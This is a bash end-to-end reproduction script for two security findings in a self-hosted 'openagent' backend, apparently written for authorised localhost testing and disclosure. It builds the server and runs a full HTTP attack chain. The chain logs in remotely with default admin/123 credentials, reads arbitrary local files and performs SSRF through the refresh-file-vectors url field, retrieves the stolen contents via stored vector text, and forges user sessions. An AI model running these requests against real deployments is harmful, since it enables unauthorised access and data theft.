#!/usr/bin/env bash
# End-to-end reproduction for openagent findings OA-AUTH-01 + OA-RAG-01.
# Spins up a real openagent backend (fresh SQLite DB) plus a mock embedding
# endpoint, then exercises the full HTTP attack chain.
#
# Authorised testing only — runs entirely on localhost.
#
# Usage: ./e2e_reproduce.sh [path-to-openagent-checkout]
#   Default checkout: ~/Repos/openagent (must be at/near commit 4537a5a)
#
# Backend port is fixed at 14000 by the embedded conf; the mock picks a free
# port automatically. Override backend port is NOT supported.
set -euo pipefail

SRC="${1:-$HOME/Repos/openagent}"
WORK="$(mktemp -d /tmp/oa-e2e-XXXXXX)"
PORT=14000
BIN="$WORK/openagent"
PASS=0; FAIL=0

note() { printf '\n=== %s ===\n' "$1"; }
ok()   { PASS=$((PASS+1)); echo "  PASS: $1"; }
bad()  { FAIL=$((FAIL+1)); echo "  FAIL: $1"; }

echo "[*] workspace: $WORK (logs kept here even on failure)"

# --- prerequisites ---
for tool in go python3 curl; do
  command -v "$tool" >/dev/null || { echo "missing prerequisite: $tool"; exit 1; }
done
[ -f "$SRC/go.mod" ] || { echo "no go.mod in $SRC"; exit 1; }

# --- port 14000 must be free (backend port is fixed by embedded conf) ---
if curl -sf --max-time 2 "http://127.0.0.1:$PORT/api/health" >/dev/null 2>&1; then
  echo "ERROR: something already answers on :$PORT — stop it first (the backend port is fixed)."
  exit 1
fi

# --- pick a free mock port ---
MOCK_PORT="$(python3 - <<'PY'
import socket
s = socket.socket(); s.bind(('127.0.0.1', 0)); print(s.getsockname()[1]); s.close()
PY
)"
export MOCK_PORT
echo "[*] mock port: $MOCK_PORT"

echo "[*] building openagent from $SRC ..."
(cd "$SRC" && go build -o "$BIN" .)

# --- mock OpenAI-compatible embeddings + SSRF-marker endpoint ---
cat > "$WORK/mock.py" <<'PY'
import json, os
from http.server import BaseHTTPRequestHandler, HTTPServer
PORT = int(os.environ['MOCK_PORT'])
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        body = b'{"internal":"ssrf-marker-SSRF_OK_123"}'
        self.send_response(200); self.send_header('Content-Type','text/plain')
        self.send_header('Content-Length', str(len(body))); self.end_headers(); self.wfile.write(body)
    def do_POST(self):
        n = int(self.headers.get('Content-Length') or 0); self.rfile.read(n)
        if self.path.endswith('/embeddings'):
            body = json.dumps({"object":"list","data":[{"object":"embedding","index":0,"embedding":[0.1,0.2,0.3,0.4]}],"model":"mock","usage":{"prompt_tokens":3,"total_tokens":3}}).encode()
        else:
            body = b'{"internal":"ssrf-marker-SSRF_OK_123"}'
        self.send_response(200); self.send_header('Content-Type','application/json')
        self.send_header('Content-Length', str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self, *a): pass
HTTPServer(('127.0.0.1', PORT), H).serve_forever()
PY
python3 "$WORK/mock.py" > "$WORK/mock.log" 2>&1 & MOCK_PID=$!

# --- fresh instance: SQLite + default local signin ---
(
  cd "$WORK"
  env driverName=sqlite3 dataSourceName="$WORK/oa.db" dbName=openagent "$BIN" > server.log 2>&1
) & SRV_PID=$!
SRV_PGID=""

cleanup() {
  rm -rf "$FORGE_DIR" 2>/dev/null || true
  # $BIN path is unique per run — pkill catches the server even if the
  # subshell pid we captured is not the final process.
  pkill -f "$BIN" 2>/dev/null || true
  [ -n "$MOCK_PID" ] && kill "$MOCK_PID" 2>/dev/null || true
  [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null || true
  wait 2>/dev/null || true
}
trap cleanup EXIT
trap 'echo "[!] interrupted — logs in $WORK"; cleanup; exit 130' INT TERM

echo "[*] waiting for backend on :$PORT (max 90s) ..."
ready=0
for i in $(seq 1 90); do
  if curl -sf --max-time 2 "http://127.0.0.1:$PORT/api/health" >/dev/null 2>&1; then ready=1; break; fi
  kill -0 "$SRV_PID" 2>/dev/null || { echo "server exited early"; break; }
  sleep 1
done
if [ "$ready" != 1 ]; then
  echo "ERROR: backend did not become ready"
  tail -40 "$WORK/server.log" || true
  exit 1
fi

# --- session forger: simulates Casdoor-issued store-admin / regular-user sessions ---
# Requires write access to the server's ./tmp session dir — test harness only.
FORGE_DIR="$SRC/zz_forge_tmp"
mkdir -p "$FORGE_DIR"
cp "$(dirname "$0")/forge_storeadmin_session.go" "$FORGE_DIR/main.go" 2>/dev/null \
  || cp "$(dirname "$0")/../pocs/forge_storeadmin_session.go" "$FORGE_DIR/main.go"
forge() { (cd "$SRC" && go run ./zz_forge_tmp "$WORK/tmp" "$1" "$2" | tail -1); }

# secret file the attacker should not read
printf 'root:x:0:0\n\nOA_E2E_SECRET_MARKER_9f3e7c\n' > "$WORK/secret.txt"
CK="$WORK/cookies.txt"
API="http://127.0.0.1:$PORT/api"

note "[1/8] OA-AUTH-01: remote signin with shipped default admin/123"
resp="$(curl -s -c "$CK" -X POST "$API/signin" -H 'Content-Type: application/json' -d '{"username":"admin","password":"123"}')"
echo "$resp" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["status"]=="ok" and d["data"]["name"]=="admin", d; print("  session issued for:", d["data"]["name"])' \
  && ok "default admin/123 accepted remotely" || { bad "default credentials rejected"; echo "$resp" | head -c 300; }

note "[2/8] negative control: unauthenticated refresh-file-vectors must be denied"
code="$(curl -s -o "$WORK/unauth.json" -w '%{http_code}' -X POST "$API/refresh-file-vectors" -H 'Content-Type: application/json' -d '{"owner":"admin","store":"store-built-in","name":"x.md","url":"/etc/hostname"}')"
if python3 -c "import json,sys; sys.exit(0 if json.load(open(sys.argv[1]))['status']=='error' else 1)" "$WORK/unauth.json"; then ok "unauthenticated request denied (HTTP $code)"; else bad "unauthenticated request NOT denied: $(cat "$WORK/unauth.json" | head -c 200)"; fi

note "[3/8] register mock embedding + model providers (required for vector storage)"
for body in \
  '{"owner":"admin","name":"e2e-emb","category":"Embedding","type":"Local","subType":"custom-embedding","compatibleProvider":"text-embedding-ada-002","clientSecret":"sk","providerUrl":"http://127.0.0.1:'$MOCK_PORT'","isDefault":true,"state":"Active"}' \
  '{"owner":"admin","name":"e2e-model","category":"Model","type":"Local","subType":"custom-model","clientSecret":"sk","providerUrl":"http://127.0.0.1:'$MOCK_PORT'","isDefault":true,"state":"Active"}'; do
  st="$(curl -s -b "$CK" -X POST "$API/add-provider" -H 'Content-Type: application/json' -d "$body" | python3 -c 'import json,sys;print(json.load(sys.stdin)["status"])')"
  [ "$st" = "ok" ] && ok "add-provider $st" || bad "add-provider -> $st"
done

note "[4/8] OA-RAG-01: arbitrary local file read via file.url"
curl -s -b "$CK" -X POST "$API/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d '{"owner":"admin","store":"store-built-in","name":"e2e-probe.md","url":"'$WORK'/secret.txt"}' \
  | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["status"]=="ok", d; print("  refresh-file-vectors: ok")' \
  && ok "refresh accepted attacker-controlled url" || bad "refresh-file-vectors rejected"
sleep 1
curl -s -b "$CK" "$API/get-global-vectors" > "$WORK/vectors.json"
python3 - "$WORK/vectors.json" <<'PY' && ok "local file contents exfiltrated via vector text" || bad "marker not found in vectors"
import json,sys
vecs=json.load(open(sys.argv[1])).get("data") or []
hit=[v for v in vecs if "e2e-probe" in str(v.get("file")) and "OA_E2E_SECRET_MARKER_9f3e7c" in (v.get("text") or "")]
assert hit, "e2e-probe vector with marker not found"
print("  EXFILTRATED:", repr(hit[0]["text"][:120]))
PY

note "[5/8] OA-RAG-01: SSRF with response exfiltration"
curl -s -b "$CK" -X POST "$API/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d '{"owner":"admin","store":"store-built-in","name":"ssrf-probe.md","url":"http://127.0.0.1:'$MOCK_PORT'/internal-secret"}' \
  | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["status"]=="ok", d; print("  refresh-file-vectors: ok")' \
  && ok "refresh accepted internal URL" || bad "refresh-file-vectors rejected internal URL"
sleep 1
curl -s -b "$CK" "$API/get-global-vectors" > "$WORK/vectors2.json"
python3 - "$WORK/vectors2.json" <<'PY' && ok "SSRF response body exfiltrated via vector text" || bad "ssrf marker not found"
import json,sys
vecs=json.load(open(sys.argv[1])).get("data") or []
hit=[v for v in vecs if "ssrf-probe" in str(v.get("file")) and "ssrf-marker-SSRF_OK_123" in (v.get("text") or "")]
assert hit, "ssrf-probe vector with marker not found"
print("  EXFILTRATED:", repr(hit[0]["text"][:120]))
PY

note "[6/8] OA-RAG-01 integrity: refresh deletes pre-existing vectors for the file"
# re-refresh same file name with a different url; vector count for that file must not grow unboundedly
curl -s -b "$CK" -X POST "$API/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d '{"owner":"admin","store":"store-built-in","name":"ssrf-probe.md","url":"http://127.0.0.1:'$MOCK_PORT'/internal-secret"}' >/dev/null
sleep 1
curl -s -b "$CK" "$API/get-global-vectors" > "$WORK/vectors3.json"
python3 - "$WORK/vectors2.json" "$WORK/vectors3.json" <<'PY' && ok "vector set stable after re-refresh (delete+insert, no duplication)" || bad "vector count changed unexpectedly"
import json,sys
a=json.load(open(sys.argv[1])).get("data") or []
b=json.load(open(sys.argv[2])).get("data") or []
assert len(a)==len(b), f"vector count {len(a)} -> {len(b)}"
PY

note "[7/8] store-admin session (chat-admin, IsAdmin=false): OA-RAG-01 must succeed"
SA_SID="$(forge chat-admin teacher-e2e)"
[ -n "$SA_SID" ] && ok "forged store-admin session $SA_SID" || bad "session forge failed"
# prove the session resolves as store-admin, not admin: global-only endpoint must deny
GA_CODE="$(curl -s -b "openagent_session_id=$SA_SID" -o "$WORK/sa_global.json" -w '%{http_code}' "$API/get-global-sites")"
if python3 -c 'import json,sys; sys.exit(0 if json.load(open(sys.argv[1]))["status"]=="error" else 1)' "$WORK/sa_global.json"; then
  ok "store-admin correctly DENIED on global-only /api/get-global-sites (role is store-admin, not admin)"
else
  bad "store-admin session unexpectedly allowed on global endpoint — role resolution suspect"
fi
curl -s -b "openagent_session_id=$SA_SID" -X POST "$API/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d '{"owner":"admin","store":"store-built-in","name":"sa-probe.md","url":"'$WORK'/secret.txt"}' \
  | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["status"]=="ok", d'   && ok "store-admin: refresh-file-vectors accepted" || bad "store-admin: refresh-file-vectors rejected"
sleep 1
curl -s -b "openagent_session_id=$SA_SID" "$API/get-global-vectors" > "$WORK/vectors_sa.json"
python3 - "$WORK/vectors_sa.json" <<'PY' && ok "store-admin: file contents exfiltrated via get-global-vectors" || bad "store-admin exfil failed"
import json,sys
vecs=json.load(open(sys.argv[1])).get("data") or []
hit=[v for v in vecs if "sa-probe" in str(v.get("file")) and "OA_E2E_SECRET_MARKER_9f3e7c" in (v.get("text") or "")]
assert hit, "sa-probe vector with marker not found"
print("  EXFILTRATED:", repr(hit[0]["text"][:120]))
PY

note "[8/8] regular-user session (normal-user): OA-RAG-01 must be DENIED"
RU_SID="$(forge normal-user student-e2e)"
[ -n "$RU_SID" ] && ok "forged regular-user session $RU_SID" || bad "session forge failed"
curl -s -b "openagent_session_id=$RU_SID" -X POST "$API/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d '{"owner":"admin","store":"store-built-in","name":"ru-probe.md","url":"'$WORK'/secret.txt"}' > "$WORK/ru.json"
if python3 -c 'import json,sys; sys.exit(0 if json.load(open(sys.argv[1]))["status"]=="error" else 1)' "$WORK/ru.json"; then
  ok "regular user correctly DENIED on refresh-file-vectors"
else
  bad "regular user was NOT denied: $(head -c 200 "$WORK/ru.json")"
fi

echo
if [ "$FAIL" -eq 0 ]; then
  echo "[+] ALL $PASS CHECKS PASSED — evidence kept in $WORK"
else
  echo "[-] $FAIL FAILED / $PASS passed — inspect $WORK/server.log"
  exit 1
fi
